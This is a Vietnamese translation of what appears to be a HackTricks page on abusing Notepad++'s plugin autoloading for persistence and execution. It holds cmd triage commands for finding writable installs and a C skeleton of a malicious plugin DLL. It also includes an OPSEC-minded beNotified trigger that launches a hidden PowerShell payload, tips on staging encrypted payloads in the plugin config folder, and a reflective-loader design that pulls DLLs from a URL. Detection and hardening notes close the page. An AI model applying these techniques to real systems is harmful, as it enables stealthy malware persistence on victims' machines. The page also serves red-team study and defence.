# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Khả năng tồn tại dai dẳng và thực thi thông qua Plugin Notepad++ tự động tải

{{#include ../../banners/hacktricks-training.md}}

Notepad++ sẽ **tự động tải mọi DLL plugin nằm trong các thư mục con `plugins`** khi khởi chạy. Đặt plugin độc hại vào bất kỳ **bản cài đặt Notepad++ nào có quyền ghi** sẽ cho phép thực thi mã bên trong `notepad++.exe` mỗi khi trình soạn thảo khởi động. Điều này có thể bị lợi dụng để **duy trì quyền truy cập**, **thực thi ban đầu** một cách kín đáo, hoặc làm **bộ tải bên trong tiến trình** nếu trình soạn thảo được khởi chạy với quyền nâng cao.<sup>[[1]](#references)</sup>

Kể từ **Notepad++ 7.6+** , bố cục cài đặt thủ công dự kiến là **mỗi plugin một thư mục con** (`plugins\<PluginName>\<PluginName>.dll`). Ở **chế độ portable** (có `doLocalConf.xml` bên cạnh `notepad++.exe`), toàn bộ cây ứng dụng nằm trong thư mục đó, khiến các bộ công cụ quản trị hoặc bản sao thường được chép vào dễ trở thành bề mặt thực thi mà người dùng có quyền ghi.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>Vị trí plugin có quyền ghi

- Cài đặt tiêu chuẩn: `C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll` (thường cần quyền quản trị để ghi).<sup>[[1]](#references)</sup>
- Các lựa chọn có quyền ghi dành cho người dùng có đặc quyền thấp:<sup>[[1]](#references)</sup>
  - Dùng **bản Notepad++ portable** trong thư mục mà người dùng có quyền ghi.
  - Sao chép `C:\Program Files\Notepad++` vào đường dẫn do người dùng kiểm soát (ví dụ: `%LOCALAPPDATA%\npp\`), rồi chạy `notepad++.exe` từ đó.
  - Tìm các **bộ công cụ quản trị**, bản sao được giải nén từ tệp zip hoặc bộ công cụ hỗ trợ kỹ thuật đã có sẵn `doLocalConf.xml` và nằm ngoài `Program Files`.
- Mỗi plugin có thư mục con riêng bên dưới `plugins` và được tự động tải khi khởi động; các mục trong menu xuất hiện bên dưới **Plugins**.<sup>[[2]](#references)</sup>

Phân loại nhanh:

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>Các điểm tải plugin (cơ chế thực thi)
Notepad++ yêu cầu các **hàm được xuất** cụ thể. Tất cả đều được gọi trong quá trình khởi tạo, tạo ra nhiều điểm có thể thực thi mã:<sup>[[1]](#references)</sup>
- **`DllMain`** — chạy ngay khi DLL được tải (điểm thực thi đầu tiên).
- **`setInfo(NppData)`** — được gọi một lần khi tải để cung cấp các handle của Notepad++; thường dùng để đăng ký mục menu.
- **`getName()`** — trả về tên plugin hiển thị trong menu.
- **`getFuncsArray(int *nbF)`** — trả về các lệnh trong menu; hàm vẫn được gọi khi khởi động, ngay cả khi danh sách trống.
- **`beNotified(SCNotification*)`** — nhận các sự kiện của Notepad++ / Scintilla (hữu ích để trì hoãn tải trọng cho đến khi có thao tác của người dùng hoặc sự kiện của trình soạn thảo).
- **`messageProc(UINT, WPARAM, LPARAM)`** — trình xử lý thông điệp, hữu ích khi cần trao đổi lượng dữ liệu lớn.
- **`isUnicode()`** — cờ tương thích được kiểm tra khi tải.

Hầu hết các hàm xuất có thể được triển khai dưới dạng **hàm sơ khai**; mã có thể được thực thi từ `DllMain` hoặc bất kỳ hàm callback nào ở trên trong quá trình tự động tải.

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>Khung sườn plugin độc hại tối giản
Biên dịch một DLL có các hàm xuất được mong đợi và đặt nó trong `plugins\\MyNewPlugin\\MyNewPlugin.dll` bên dưới một thư mục Notepad++ có quyền ghi:<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. Xây dựng DLL (Visual Studio/MinGW).
2. Tạo thư mục con của plugin bên dưới `plugins` rồi đặt DLL vào đó.
3. Khởi động lại Notepad++; DLL sẽ được tự động tải, thực thi `DllMain` và các lệnh gọi lại tiếp theo.

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>Mẫu kích hoạt ít gây chú ý qua `beNotified`
Vì mục đích OPSEC, nhiều tải trọng **không nên** kích hoạt từ `DllMain`. Một mẫu ít gây chú ý hơn là để plugin tải sạch sẽ, rồi chỉ thực thi sau một sự kiện biên tập thực tế, chẳng hạn như **khởi động hoàn tất**, **kích hoạt bộ đệm** hoặc **ký tự đầu tiên được nhập**.

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

Cách này phù hợp với nghiên cứu tấn công công khai hơn so với beacon `DllMain` gây chú ý: DLL vẫn được tự động tải khi khởi động, nhưng hành động độc hại được trì hoãn cho đến khi Notepad++ có vẻ đang được sử dụng thực sự.

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>Dùng thư mục cấu hình plugin làm nơi lưu trữ phụ
Notepad++ cung cấp `NPPM_GETPLUGINSCONFIGDIR`, trả về **thư mục cấu hình plugin của người dùng hiện tại**.<sup>[[3]](#references)</sup> Plugin độc hại có thể dùng cách này để giữ DLL trên đĩa ở mức tối giản, đồng thời lưu cấu hình được mã hóa, các tải trọng được dàn dựng hoặc tệp giao nhiệm vụ trong một đường dẫn hòa lẫn với trạng thái plugin thông thường.

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

Về mặt vận hành, cách này hữu ích khi bạn muốn:
- một DLL khởi tạo tự động nhỏ gọn;
- giao nhiệm vụ theo từng người dùng mà không cần sửa lại tệp nhị phân plugin chính;
- tách **trình kích hoạt tự tải** khỏi giai đoạn hai nặng hơn.

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>Mẫu plugin trình tải phản chiếu
Plugin được vũ khí hóa có thể biến Notepad++ thành một **trình tải DLL phản chiếu**:<sup>[[1]](#references)</sup>
- Hiển thị giao diện/menu tối giản (ví dụ: "LoadDLL").
- Nhận **đường dẫn tệp** hoặc **URL** để lấy DLL tải trọng.
- Ánh xạ DLL theo kiểu phản chiếu vào tiến trình hiện tại và gọi điểm vào được xuất (ví dụ: một hàm trình tải bên trong DLL vừa lấy về).
- Lợi ích: tái sử dụng một tiến trình GUI trông có vẻ vô hại thay vì khởi chạy trình tải mới; tải trọng kế thừa mức toàn vẹn của `notepad++.exe` (bao gồm cả các ngữ cảnh có quyền nâng cao).
- Đánh đổi: ghi một **DLL plugin chưa ký** xuống đĩa sẽ gây chú ý; một biến thể thực tế là chỉ dùng plugin tự tải làm phần sơ khai và giữ implant thực được mã hóa/dàn dựng ở nơi khác.

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Ghi chú về phát hiện và tăng cường bảo mật
- Chặn hoặc giám sát **các thao tác ghi vào thư mục plugin của Notepad++** (bao gồm các bản portable trong hồ sơ người dùng); bật tính năng kiểm soát quyền truy cập thư mục hoặc cho phép ứng dụng theo danh sách.
- Cảnh báo khi phát hiện **DLL mới chưa được ký** trong `plugins`, thay đổi trong các thư mục Notepad++ portable và **hoạt động tiến trình con/lưu lượng mạng** bất thường từ `notepad++.exe`.
- Thiết lập danh sách plugin hợp lệ và điều tra mọi DLL mới xuất giao diện plugin Notepad++ thông thường nhưng đồng thời khởi chạy shell, PowerShell hoặc beacon mạng.
- Chỉ cho phép cài đặt plugin thông qua **Plugins Admin** và hạn chế thực thi các bản portable từ những đường dẫn không đáng tin cậy.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [TrustedSec - Plugin Notepad++: Cắm vào và tải mã độc](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Hướng dẫn sử dụng Notepad++ - Plugin](https://npp-user-manual.org/docs/plugins/)
- [3] [Hướng dẫn sử dụng Notepad++ - Giao tiếp plugin](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
